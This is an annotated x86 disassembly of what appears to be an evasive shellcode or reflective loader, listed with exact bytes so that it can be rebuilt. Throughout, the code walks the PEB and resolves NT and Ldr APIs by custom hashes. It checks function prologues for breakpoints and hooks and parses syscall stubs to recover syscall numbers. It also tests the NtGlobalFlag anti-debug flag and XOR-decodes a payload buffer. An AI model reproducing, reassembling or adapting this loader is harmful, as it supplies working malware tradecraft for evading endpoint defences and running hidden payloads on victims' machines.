000014fd: 89 f7                      mov edi, esi
000014ff: 85 d2                      test edx, edx
00001501: 74 0d                      je 0x1510
00001503: 8b 44 24 18                mov eax, dword ptr [esp + 0x18]
00001507: 8b 18                      mov ebx, dword ptr [eax]
00001509: eb b5                      jmp 0x14c0
0000150b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000150f: 90                         nop
00001510: 5b                         pop ebx
00001511: 5e                         pop esi
00001512: 5f                         pop edi
00001513: 5d                         pop ebp
00001514: c3                         ret
00001515: 90                         nop
00001516: 90                         nop
00001517: 90                         nop
00001518: 90                         nop
00001519: 90                         nop
0000151a: 90                         nop
0000151b: 90                         nop
0000151c: 90                         nop
0000151d: 90                         nop
0000151e: 90                         nop
0000151f: 90                         nop
00001520: 53                         push ebx
00001521: 8b 44 24 08                mov eax, dword ptr [esp + 8]
00001525: 8b 4c 24 0c                mov ecx, dword ptr [esp + 0xc]
00001529: 80 78 ff cc                cmp byte ptr [eax - 1], 0xcc
0000152d: 74 3e                      je 0x156d
0000152f: 8b 54 24 10                mov edx, dword ptr [esp + 0x10]
00001533: 85 d2                      test edx, edx
00001535: 74 19                      je 0x1550
00001537: 80 78 03 e9                cmp byte ptr [eax + 3], 0xe9
0000153b: 0f b6 18                   movzx ebx, byte ptr [eax]
0000153e: 74 05                      je 0x1545
00001540: 80 fb e9                   cmp bl, 0xe9
00001543: 75 33                      jne 0x1578
00001545: 83 c1 01                   add ecx, 1
00001548: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000154f: 90                         nop
00001550: 89 c2                      mov edx, eax
00001552: 83 e8 20                   sub eax, 0x20
00001555: 80 78 03 e9                cmp byte ptr [eax + 3], 0xe9
00001559: 0f b6 5a e0                movzx ebx, byte ptr [edx - 0x20]
0000155d: 74 05                      je 0x1564
0000155f: 80 fb e9                   cmp bl, 0xe9
00001562: 75 14                      jne 0x1578
00001564: 83 c1 01                   add ecx, 1
00001567: 80 7a df cc                cmp byte ptr [edx - 0x21], 0xcc
0000156b: 75 e3                      jne 0x1550
0000156d: 31 d2                      xor edx, edx
0000156f: 89 d0                      mov eax, edx
00001571: 5b                         pop ebx
00001572: c3                         ret
00001573: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001577: 90                         nop
00001578: 31 d2                      xor edx, edx
0000157a: 80 fb b8                   cmp bl, 0xb8
0000157d: 75 f0                      jne 0x156f
0000157f: 80 78 05 e8                cmp byte ptr [eax + 5], 0xe8
00001583: 75 ea                      jne 0x156f
00001585: 80 78 06 03                cmp byte ptr [eax + 6], 3
00001589: 75 e4                      jne 0x156f
0000158b: 80 78 0d 8b                cmp byte ptr [eax + 0xd], 0x8b
0000158f: 75 de                      jne 0x156f
00001591: 80 78 0e d4                cmp byte ptr [eax + 0xe], 0xd4
00001595: 75 d8                      jne 0x156f
00001597: 0f b6 50 02                movzx edx, byte ptr [eax + 2]
0000159b: 89 d3                      mov ebx, edx
0000159d: 0f b6 50 01                movzx edx, byte ptr [eax + 1]
000015a1: c1 e3 08                   shl ebx, 8
000015a4: 09 da                      or edx, ebx
000015a6: 01 ca                      add edx, ecx
000015a8: eb c5                      jmp 0x156f
000015aa: 90                         nop
000015ab: 90                         nop
000015ac: 90                         nop
000015ad: 90                         nop
000015ae: 90                         nop
000015af: 90                         nop
; --- custom 32-bit API-name hash (case-sensitive export name) ---
000015b0: 53                         push ebx
000015b1: 8b 5c 24 08                mov ebx, dword ptr [esp + 8]
000015b5: 0f be 13                   movsx edx, byte ptr [ebx]
000015b8: 84 d2                      test dl, dl
000015ba: 74 44                      je 0x1600
000015bc: b9 10 00 00 00             mov ecx, 0x10
000015c1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000015c8: 8d 04 0a                   lea eax, [edx + ecx]
000015cb: 83 c3 01                   add ebx, 1
000015ce: 89 c2                      mov edx, eax
000015d0: c1 ea 08                   shr edx, 8
000015d3: 01 d0                      add eax, edx
000015d5: 0f be 13                   movsx edx, byte ptr [ebx]
000015d8: 89 c1                      mov ecx, eax
000015da: c1 e1 07                   shl ecx, 7
000015dd: 31 c1                      xor ecx, eax
000015df: 84 d2                      test dl, dl
000015e1: 75 e5                      jne 0x15c8
000015e3: 89 c8                      mov eax, ecx
000015e5: 5b                         pop ebx
000015e6: 83 f0 09                   xor eax, 9
000015e9: 01 c1                      add ecx, eax
000015eb: 89 c8                      mov eax, ecx
000015ed: c1 e0 0d                   shl eax, 0xd
000015f0: 31 c8                      xor eax, ecx
000015f2: 89 c1                      mov ecx, eax
000015f4: c1 e9 13                   shr ecx, 0x13
000015f7: 01 c8                      add eax, ecx
000015f9: c3                         ret
000015fa: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001600: b8 29 20 05 00             mov eax, 0x52029
00001605: 5b                         pop ebx
00001606: c3                         ret
00001607: 90                         nop
00001608: 90                         nop
00001609: 90                         nop
0000160a: 90                         nop
0000160b: 90                         nop
0000160c: 90                         nop
0000160d: 90                         nop
0000160e: 90                         nop
0000160f: 90                         nop
00001610: 57                         push edi
00001611: 56                         push esi
00001612: 53                         push ebx
00001613: 83 ec 10                   sub esp, 0x10
00001616: 8b 5c 24 24                mov ebx, dword ptr [esp + 0x24]
0000161a: 8b 74 24 20                mov esi, dword ptr [esp + 0x20]
0000161e: 85 db                      test ebx, ebx
00001620: 74 5e                      je 0x1680
00001622: e8 69 fb ff ff             call 0x1190
00001627: c7 44 24 04 97 ed 11 d8    mov dword ptr [esp + 4], 0xd811ed97   ; API hash 0xd811ed97 -> RtlAllocateHeap
0000162f: 89 44 24 08                mov dword ptr [esp + 8], eax
00001633: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
0000163a: e8 61 f9 ff ff             call 0xfa0
0000163f: 8d 4b 01                   lea ecx, [ebx + 1]
00001642: 64 8b 15 18 00 00 00       mov edx, dword ptr fs:[0x18]
00001649: 89 4c 24 08                mov dword ptr [esp + 8], ecx
0000164d: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00001655: 8b 52 30                   mov edx, dword ptr [edx + 0x30]
00001658: 8b 52 18                   mov edx, dword ptr [edx + 0x18]
0000165b: 89 14 24                   mov dword ptr [esp], edx
0000165e: ff d0                      call eax
00001660: 83 ec 0c                   sub esp, 0xc
00001663: 85 f6                      test esi, esi
00001665: 74 0e                      je 0x1675
00001667: 85 c0                      test eax, eax
00001669: 74 15                      je 0x1680
0000166b: 01 f3                      add ebx, esi
0000166d: 89 c7                      mov edi, eax
0000166f: 90                         nop
00001670: a4                         movsb byte ptr es:[edi], byte ptr [esi]
00001671: 39 f3                      cmp ebx, esi
00001673: 75 fb                      jne 0x1670
00001675: 83 c4 10                   add esp, 0x10
00001678: 5b                         pop ebx
00001679: 5e                         pop esi
0000167a: 5f                         pop edi
0000167b: c3                         ret
0000167c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001680: 83 c4 10                   add esp, 0x10
00001683: 31 c0                      xor eax, eax
00001685: 5b                         pop ebx
00001686: 5e                         pop esi
00001687: 5f                         pop edi
00001688: c3                         ret
00001689: 90                         nop
0000168a: 90                         nop
0000168b: 90                         nop
0000168c: 90                         nop
0000168d: 90                         nop
0000168e: 90                         nop
0000168f: 90                         nop
00001690: 56                         push esi
00001691: 53                         push ebx
00001692: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
00001696: 85 db                      test ebx, ebx
00001698: 74 56                      je 0x16f0
0000169a: 89 d8                      mov eax, ebx
0000169c: e8 2f 0e 00 00             call 0x24d0
000016a1: 8d 34 00                   lea esi, [eax + eax]
000016a4: 01 de                      add esi, ebx
000016a6: b9 10 00 00 00             mov ecx, 0x10
000016ab: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000016af: 90                         nop
000016b0: 0f b6 03                   movzx eax, byte ptr [ebx]
000016b3: 3c 60                      cmp al, 0x60
000016b5: 8d 50 e0                   lea edx, [eax - 0x20]
000016b8: 0f 47 c2                   cmova eax, edx
000016bb: 83 c3 01                   add ebx, 1
000016be: 0f b6 d0                   movzx edx, al
000016c1: 8d 04 0a                   lea eax, [edx + ecx]
000016c4: 89 c2                      mov edx, eax
000016c6: c1 ea 08                   shr edx, 8
000016c9: 01 d0                      add eax, edx
000016cb: 89 c1                      mov ecx, eax
000016cd: c1 e1 07                   shl ecx, 7
000016d0: 31 c1                      xor ecx, eax
000016d2: 39 f3                      cmp ebx, esi
000016d4: 75 da                      jne 0x16b0
000016d6: 89 c8                      mov eax, ecx
000016d8: 5b                         pop ebx
000016d9: 5e                         pop esi
000016da: 83 f0 09                   xor eax, 9
000016dd: 01 c8                      add eax, ecx
000016df: 89 c1                      mov ecx, eax
000016e1: c1 e1 0d                   shl ecx, 0xd
000016e4: 31 c8                      xor eax, ecx
000016e6: 89 c1                      mov ecx, eax
000016e8: c1 e9 13                   shr ecx, 0x13
000016eb: 01 c8                      add eax, ecx
000016ed: c3                         ret
000016ee: 66 90                      nop   ; GAS-encoding override (exact bytes)
000016f0: 31 f6                      xor esi, esi
000016f2: eb b0                      jmp 0x16a4
000016f4: 90                         nop
000016f5: 90                         nop
000016f6: 90                         nop
000016f7: 90                         nop
000016f8: 90                         nop
000016f9: 90                         nop
000016fa: 90                         nop
000016fb: 90                         nop
000016fc: 90                         nop
000016fd: 90                         nop
000016fe: 90                         nop
000016ff: 90                         nop
00001700: 55                         push ebp
00001701: 31 c0                      xor eax, eax
00001703: b9 4c 00 00 00             mov ecx, 0x4c
00001708: 57                         push edi
00001709: 56                         push esi
0000170a: 53                         push ebx
0000170b: 81 ec 2c 03 00 00          sub esp, 0x32c
00001711: 8d 5c 24 60                lea ebx, [esp + 0x60]
00001715: 89 df                      mov edi, ebx
00001717: f3 ab                      rep stosd dword ptr es:[edi], eax
00001719: 8b 84 24 40 03 00 00       mov eax, dword ptr [esp + 0x340]
00001720: 89 84 24 74 01 00 00       mov dword ptr [esp + 0x174], eax
00001727: 8b 84 24 44 03 00 00       mov eax, dword ptr [esp + 0x344]
0000172e: 89 84 24 78 01 00 00       mov dword ptr [esp + 0x178], eax
00001735: 8b 84 24 48 03 00 00       mov eax, dword ptr [esp + 0x348]
0000173c: 89 84 24 7c 01 00 00       mov dword ptr [esp + 0x17c], eax
00001743: 8b 84 24 4c 03 00 00       mov eax, dword ptr [esp + 0x34c]
0000174a: 89 84 24 80 01 00 00       mov dword ptr [esp + 0x180], eax
00001751: e8 3b e9 ff ff             call 0x91
00001756: 89 84 24 70 01 00 00       mov dword ptr [esp + 0x170], eax
0000175d: 64 8b 15 30 00 00 00       mov edx, dword ptr fs:[0x30]
00001764: 0f b6 42 68                movzx eax, byte ptr [edx + 0x68]
00001768: 83 e0 70                   and eax, 0x70
0000176b: 3c 70                      cmp al, 0x70
0000176d: 0f 84 00 05 00 00          je 0x1c73
00001773: 8b 42 0c                   mov eax, dword ptr [edx + 0xc]
00001776: eb 0b                      jmp 0x1783
00001778: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000177f: 90                         nop
00001780: 83 e8 01                   sub eax, 1
00001783: 66 81 38 4d 5a             cmp word ptr [eax], 0x5a4d   ; literal "MZ"
00001788: 75 f6                      jne 0x1780
0000178a: 8b 50 3c                   mov edx, dword ptr [eax + 0x3c]
0000178d: 8d 4a c0                   lea ecx, [edx - 0x40]
00001790: 81 f9 bf 03 00 00          cmp ecx, 0x3bf
00001796: 77 e8                      ja 0x1780
00001798: 81 3c 10 50 45 00 00       cmp dword ptr [eax + edx], 0x4550
0000179f: 75 df                      jne 0x1780
000017a1: 89 44 24 08                mov dword ptr [esp + 8], eax
000017a5: c7 44 24 04 10 39 1f ce    mov dword ptr [esp + 4], 0xce1f3910   ; API hash 0xce1f3910 -> NtProtectVirtualMemory
000017ad: 89 1c 24                   mov dword ptr [esp], ebx
000017b0: 89 44 24 60                mov dword ptr [esp + 0x60], eax
000017b4: e8 e7 f7 ff ff             call 0xfa0
000017b9: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000017c1: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000017c9: 89 04 24                   mov dword ptr [esp], eax
000017cc: 89 84 24 f8 00 00 00       mov dword ptr [esp + 0xf8], eax
000017d3: e8 48 fd ff ff             call 0x1520
000017d8: 66 89 84 24 fc 00 00 00    mov word ptr [esp + 0xfc], ax
000017e0: 8b 84 24 f8 00 00 00       mov eax, dword ptr [esp + 0xf8]
000017e7: 89 04 24                   mov dword ptr [esp], eax
000017ea: e8 e1 f9 ff ff             call 0x11d0
000017ef: c7 44 24 04 52 09 2a 6e    mov dword ptr [esp + 4], 0x6e2a0952   ; API hash 0x6e2a0952 -> NtFlushInstructionCache
000017f7: 89 84 24 00 01 00 00       mov dword ptr [esp + 0x100], eax
000017fe: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
00001802: 89 1c 24                   mov dword ptr [esp], ebx
00001805: 89 44 24 08                mov dword ptr [esp + 8], eax
00001809: e8 92 f7 ff ff             call 0xfa0
0000180e: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00001816: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000181e: 89 04 24                   mov dword ptr [esp], eax
00001821: 89 84 24 10 01 00 00       mov dword ptr [esp + 0x110], eax
00001828: e8 f3 fc ff ff             call 0x1520
0000182d: 66 89 84 24 14 01 00 00    mov word ptr [esp + 0x114], ax
00001835: 8b 84 24 10 01 00 00       mov eax, dword ptr [esp + 0x110]
0000183c: 89 04 24                   mov dword ptr [esp], eax
0000183f: e8 8c f9 ff ff             call 0x11d0
00001844: c7 44 24 04 cb 8e d3 7c    mov dword ptr [esp + 4], 0x7cd38ecb   ; API hash 0x7cd38ecb -> RtlFreeHeap
0000184c: 89 84 24 18 01 00 00       mov dword ptr [esp + 0x118], eax
00001853: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
00001857: 89 1c 24                   mov dword ptr [esp], ebx
0000185a: 89 44 24 08                mov dword ptr [esp + 8], eax
0000185e: e8 3d f7 ff ff             call 0xfa0
00001863: c7 44 24 04 4c 6c 1b 45    mov dword ptr [esp + 4], 0x451b6c4c   ; API hash 0x451b6c4c -> LdrGetDllHandleEx
0000186b: 89 84 24 c4 00 00 00       mov dword ptr [esp + 0xc4], eax
00001872: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
00001876: 89 1c 24                   mov dword ptr [esp], ebx
00001879: 89 44 24 08                mov dword ptr [esp + 8], eax
0000187d: e8 1e f7 ff ff             call 0xfa0
00001882: c7 44 24 04 25 f8 e6 12    mov dword ptr [esp + 4], 0x12e6f825   ; API hash 0x12e6f825 -> LdrGetProcedureAddress
0000188a: 89 84 24 d0 00 00 00       mov dword ptr [esp + 0xd0], eax
00001891: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
00001895: 89 1c 24                   mov dword ptr [esp], ebx
00001898: 89 44 24 08                mov dword ptr [esp + 8], eax
0000189c: e8 ff f6 ff ff             call 0xfa0
000018a1: c7 44 24 04 f4 ba fd 45    mov dword ptr [esp + 4], 0x45fdbaf4   ; API hash 0x45fdbaf4 -> RtlExitUserThread
000018a9: 89 84 24 cc 00 00 00       mov dword ptr [esp + 0xcc], eax
000018b0: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
000018b4: 89 1c 24                   mov dword ptr [esp], ebx
000018b7: 89 44 24 08                mov dword ptr [esp + 8], eax
000018bb: e8 e0 f6 ff ff             call 0xfa0
000018c0: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000018c8: c7 44 24 04 5a 3d 6e fe    mov dword ptr [esp + 4], 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
000018d0: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
000018d7: 89 84 24 c0 00 00 00       mov dword ptr [esp + 0xc0], eax
000018de: c7 44 24 50 00 00 00 00    mov dword ptr [esp + 0x50], 0
000018e6: c7 44 24 54 00 00 00 00    mov dword ptr [esp + 0x54], 0
000018ee: e8 bd f7 ff ff             call 0x10b0
000018f3: 89 04 24                   mov dword ptr [esp], eax
000018f6: 89 44 24 54                mov dword ptr [esp + 0x54], eax
000018fa: e8 b1 0b 00 00             call 0x24b0
000018ff: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001907: 01 c0                      add eax, eax
00001909: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001911: 66 89 44 24 50             mov word ptr [esp + 0x50], ax
00001916: 83 c0 02                   add eax, 2
00001919: 66 89 44 24 52             mov word ptr [esp + 0x52], ax
0000191e: 8d 44 24 64                lea eax, [esp + 0x64]
00001922: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00001926: 8d 44 24 50                lea eax, [esp + 0x50]
0000192a: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000192e: c7 04 24 01 00 00 00       mov dword ptr [esp], 1
00001935: ff 94 24 d0 00 00 00       call dword ptr [esp + 0xd0]
0000193c: 83 ec 14                   sub esp, 0x14
0000193f: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00001947: c7 44 24 04 2f 7e f3 cf    mov dword ptr [esp + 4], 0xcff37e2f   ; module-name hash 0xcff37e2f -> kernelbase.dll
0000194f: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001956: c7 44 24 58 00 00 00 00    mov dword ptr [esp + 0x58], 0
0000195e: c7 44 24 5c 00 00 00 00    mov dword ptr [esp + 0x5c], 0
00001966: e8 45 f7 ff ff             call 0x10b0
0000196b: 89 04 24                   mov dword ptr [esp], eax
0000196e: 89 44 24 5c                mov dword ptr [esp + 0x5c], eax
00001972: e8 39 0b 00 00             call 0x24b0
00001977: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
0000197f: 01 c0                      add eax, eax
00001981: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001989: 66 89 44 24 58             mov word ptr [esp + 0x58], ax
0000198e: 83 c0 02                   add eax, 2
00001991: 66 89 44 24 5a             mov word ptr [esp + 0x5a], ax
00001996: 8d 44 24 68                lea eax, [esp + 0x68]
0000199a: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000199e: 8d 44 24 58                lea eax, [esp + 0x58]
000019a2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000019a6: c7 04 24 01 00 00 00       mov dword ptr [esp], 1
000019ad: ff 94 24 d0 00 00 00       call dword ptr [esp + 0xd0]
000019b4: 83 ec 14                   sub esp, 0x14
000019b7: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
000019bb: c7 44 24 04 71 c6 07 00    mov dword ptr [esp + 4], 0x7c671   ; API hash 0x0007c671 -> CreateThread
000019c3: 89 1c 24                   mov dword ptr [esp], ebx
000019c6: 89 44 24 08                mov dword ptr [esp + 8], eax
000019ca: e8 d1 f5 ff ff             call 0xfa0
000019cf: 89 1c 24                   mov dword ptr [esp], ebx
000019d2: 89 84 24 9c 00 00 00       mov dword ptr [esp + 0x9c], eax
000019d9: 8b 84 24 50 03 00 00       mov eax, dword ptr [esp + 0x350]
000019e0: 89 44 24 04                mov dword ptr [esp + 4], eax
000019e4: e8 37 0b 00 00             call 0x2520
000019e9: 8b 10                      mov edx, dword ptr [eax]
000019eb: 89 c6                      mov esi, eax
000019ed: 8b 40 04                   mov eax, dword ptr [eax + 4]
000019f0: 89 c7                      mov edi, eax
000019f2: 09 d7                      or edi, edx
000019f4: 0f 85 b6 03 00 00          jne 0x1db0
000019fa: 8b 46 08                   mov eax, dword ptr [esi + 8]
000019fd: 85 c0                      test eax, eax
000019ff: 0f 85 79 02 00 00          jne 0x1c7e
00001a05: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00001a0c: 85 c0                      test eax, eax
00001a0e: 0f 84 b1 03 00 00          je 0x1dc5
00001a14: 89 04 24                   mov dword ptr [esp], eax
00001a17: e8 04 0a 00 00             call 0x2420
00001a1c: 8b 94 24 5c 01 00 00       mov edx, dword ptr [esp + 0x15c]
00001a23: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
00001a27: 89 54 24 30                mov dword ptr [esp + 0x30], edx
00001a2b: 8b bc 24 68 01 00 00       mov edi, dword ptr [esp + 0x168]
00001a32: 89 f8                      mov eax, edi
00001a34: 89 bc 24 90 01 00 00       mov dword ptr [esp + 0x190], edi
00001a3b: 88 44 24 37                mov byte ptr [esp + 0x37], al
00001a3f: 8b 84 24 88 01 00 00       mov eax, dword ptr [esp + 0x188]
00001a46: 85 c0                      test eax, eax
00001a48: 74 55                      je 0x1a9f
00001a4a: 85 d2                      test edx, edx
00001a4c: 0f 84 eb 03 00 00          je 0x1e3d
00001a52: 8b 7c 24 2c                mov edi, dword ptr [esp + 0x2c]
00001a56: 8b 94 24 8c 01 00 00       mov edx, dword ptr [esp + 0x18c]
00001a5d: 89 7c 24 10                mov dword ptr [esp + 0x10], edi
00001a61: 8b 7c 24 30                mov edi, dword ptr [esp + 0x30]
00001a65: 89 54 24 04                mov dword ptr [esp + 4], edx
00001a69: 89 14 24                   mov dword ptr [esp], edx
00001a6c: 89 44 24 08                mov dword ptr [esp + 8], eax
00001a70: 89 7c 24 0c                mov dword ptr [esp + 0xc], edi
00001a74: e8 47 e6 ff ff             call 0xc0
00001a79: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
00001a7d: c7 44 24 04 b8 5a 18 c5    mov dword ptr [esp + 4], 0xc5185ab8   ; 0xc5185ab8: unresolved API hash (used with export resolver)
00001a85: 89 1c 24                   mov dword ptr [esp], ebx
00001a88: 89 44 24 08                mov dword ptr [esp + 8], eax
00001a8c: e8 0f f5 ff ff             call 0xfa0
00001a91: 8b 94 24 5c 01 00 00       mov edx, dword ptr [esp + 0x15c]
00001a98: 89 84 24 bc 00 00 00       mov dword ptr [esp + 0xbc], eax
00001a9f: 85 d2                      test edx, edx
00001aa1: 74 37                      je 0x1ada
00001aa3: 8b 6c 24 2c                mov ebp, dword ptr [esp + 0x2c]
00001aa7: 85 ed                      test ebp, ebp
00001aa9: 7e 2f                      jle 0x1ada
00001aab: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
00001aaf: 0f b6 4c 24 37             movzx ecx, byte ptr [esp + 0x37]
00001ab4: 31 ff                      xor edi, edi
00001ab6: 89 c2                      mov edx, eax
00001ab8: 01 c5                      add ebp, eax
00001aba: 31 c0                      xor eax, eax
00001abc: eb 0a                      jmp 0x1ac8
00001abe: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001ac0: 0f b6 8c 04 90 01 00 00    movzx ecx, byte ptr [esp + eax + 0x190]
00001ac8: 83 c0 01                   add eax, 1
00001acb: 30 0a                      xor byte ptr [edx], cl
00001acd: 83 f8 04                   cmp eax, 4
00001ad0: 0f 44 c7                   cmove eax, edi
00001ad3: 83 c2 01                   add edx, 1
00001ad6: 39 d5                      cmp ebp, edx
00001ad8: 75 e6                      jne 0x1ac0
00001ada: 8b 7c 24 2c                mov edi, dword ptr [esp + 0x2c]
00001ade: 8b 84 24 7c 01 00 00       mov eax, dword ptr [esp + 0x17c]
00001ae5: 8b 94 24 80 01 00 00       mov edx, dword ptr [esp + 0x180]
00001aec: 89 7c 24 10                mov dword ptr [esp + 0x10], edi
00001af0: 8b 7c 24 30                mov edi, dword ptr [esp + 0x30]
00001af4: 89 54 24 08                mov dword ptr [esp + 8], edx
00001af8: 89 44 24 04                mov dword ptr [esp + 4], eax
00001afc: 89 04 24                   mov dword ptr [esp], eax
00001aff: 89 7c 24 0c                mov dword ptr [esp + 0xc], edi
00001b03: e8 b8 e5 ff ff             call 0xc0
00001b08: 8b 8c 24 5c 01 00 00       mov ecx, dword ptr [esp + 0x15c]
00001b0f: 8b 84 24 80 01 00 00       mov eax, dword ptr [esp + 0x180]
00001b16: 8b 94 24 7c 01 00 00       mov edx, dword ptr [esp + 0x17c]
00001b1d: 85 c9                      test ecx, ecx
00001b1f: 0f 84 0f 03 00 00          je 0x1e34
00001b25: 8d 44 02 f8                lea eax, [edx + eax - 8]
00001b29: 89 74 24 04                mov dword ptr [esp + 4], esi
00001b2d: 89 1c 24                   mov dword ptr [esp], ebx
00001b30: 89 84 24 84 01 00 00       mov dword ptr [esp + 0x184], eax
00001b37: e8 64 ea ff ff             call 0x5a0
00001b3c: 8b 56 20                   mov edx, dword ptr [esi + 0x20]
00001b3f: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b45: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b49: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b51: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b54: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b57: 89 04 24                   mov dword ptr [esp], eax
00001b5a: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001b61: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00001b64: 83 ec 0c                   sub esp, 0xc
00001b67: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b6d: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b71: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b79: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b7c: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b7f: 89 04 24                   mov dword ptr [esp], eax
00001b82: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001b89: 8b 56 30                   mov edx, dword ptr [esi + 0x30]
00001b8c: 83 ec 0c                   sub esp, 0xc
00001b8f: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b95: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b99: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001ba1: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001ba4: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001ba7: 89 04 24                   mov dword ptr [esp], eax
00001baa: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001bb1: 8b 56 28                   mov edx, dword ptr [esi + 0x28]
00001bb4: 83 ec 0c                   sub esp, 0xc
00001bb7: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001bbd: 89 54 24 08                mov dword ptr [esp + 8], edx
00001bc1: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001bc9: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001bcc: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001bcf: 89 04 24                   mov dword ptr [esp], eax
00001bd2: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001bd9: 83 ec 0c                   sub esp, 0xc
00001bdc: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001be2: 89 74 24 08                mov dword ptr [esp + 8], esi
00001be6: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001bee: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001bf1: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001bf4: 89 04 24                   mov dword ptr [esp], eax
00001bf7: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001bfe: 83 ec 0c                   sub esp, 0xc
00001c01: 8b 94 24 8c 01 00 00       mov edx, dword ptr [esp + 0x18c]
00001c08: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c0e: 89 54 24 08                mov dword ptr [esp + 8], edx
00001c12: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c1a: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c1d: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c20: 89 04 24                   mov dword ptr [esp], eax
00001c23: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001c2a: 83 ec 0c                   sub esp, 0xc
00001c2d: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00001c34: 85 c0                      test eax, eax
00001c36: 0f 84 c3 01 00 00          je 0x1dff
00001c3c: 64 8b 15 18 00 00 00       mov edx, dword ptr fs:[0x18]
00001c43: 89 44 24 08                mov dword ptr [esp + 8], eax
00001c47: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c4f: 8b 42 30                   mov eax, dword ptr [edx + 0x30]
00001c52: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c55: 89 04 24                   mov dword ptr [esp], eax
00001c58: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001c5f: 83 ec 0c                   sub esp, 0xc
00001c62: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001c69: ff 94 24 c0 00 00 00       call dword ptr [esp + 0xc0]
00001c70: 83 ec 04                   sub esp, 4
00001c73: 81 c4 2c 03 00 00          add esp, 0x32c
00001c79: 5b                         pop ebx
00001c7a: 5e                         pop esi
00001c7b: 5f                         pop edi
00001c7c: 5d                         pop ebp
00001c7d: c3                         ret
00001c7e: 8d 50 ff                   lea edx, [eax - 1]
00001c81: 83 fa 01                   cmp edx, 1
00001c84: 0f 86 39 02 00 00          jbe 0x1ec3
00001c8a: 83 f8 03                   cmp eax, 3
00001c8d: 0f 84 a9 02 00 00          je 0x1f3c
00001c93: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00001c96: 85 d2                      test edx, edx
00001c98: 0f 84 67 fd ff ff          je 0x1a05
00001c9e: 8b 4e 0c                   mov ecx, dword ptr [esi + 0xc]
00001ca1: 85 c9                      test ecx, ecx
